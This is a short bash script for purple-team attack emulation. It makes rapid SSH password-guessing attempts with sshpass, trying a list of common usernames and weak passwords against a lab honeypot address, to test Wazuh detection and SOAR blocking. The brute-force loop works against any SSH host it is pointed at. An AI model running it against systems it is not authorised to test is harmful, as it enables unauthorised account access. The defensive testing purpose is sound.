#!/usr/bin/env bash
# ==============================================================================
# ENTERPRISE SOC & DFIR PLATFORM — PURPLE TEAM ATTACK EMULATION
# ==============================================================================
# Technique: T1110.001 - Brute Force: Password Guessing (SSH)
# Target Layer: Section 08 (Detection Engineering - Sigma Rule t1110)
# Description: Simulates a rapid dictionary brute-force attack against a target
#              SSH daemon to validate Wazuh correlation rules and SOAR blocking.
# ==============================================================================

TARGET_HOST="${1:-192.168.10.101}" # Default: VM3 T-Pot Honeypot Node
PORT="${2:-22}"
USER_LIST=("root" "admin" "ubuntu" "test" "guest" "service_account")
PASS_LIST=("123456" "password" "admin123" "root2026" "Welcome1" "P@ssword1!")

echo "========================================================================"
echo " [!] PURPLE TEAM EMULATION: T1110.001 SSH BRUTE FORCE ATTACK"
echo " [!] TARGET HOST: $TARGET_HOST:$PORT"
echo "========================================================================"

count=0
for u in "${USER_LIST[@]}"; do
    for p in "${PASS_LIST[@]}"; do
        count=$((count + 1))
        echo " [*] Attempt #$count: Testing login $u:$p -> $TARGET_HOST..."
        
        # Simulate SSH authentication failure logging without interactive prompt
        sshpass -p "$p" ssh -o StrictHostKeyChecking=no -o ConnectTimeout=2 -p "$PORT" "$u@$TARGET_HOST" "exit" 2>/dev/null
        
        # Micro-delay to avoid TCP exhaustion while triggering 5 threshold in 30s
        sleep 0.5
    done
done

echo "========================================================================"
echo " [+] Emulation Complete! Fired $count authentication attempts."
echo " [*] CHECK SOC DASHBOARD (§08 Detections & §12 SOAR) FOR AUTOMATED CONTAINMENT!"
echo "========================================================================"
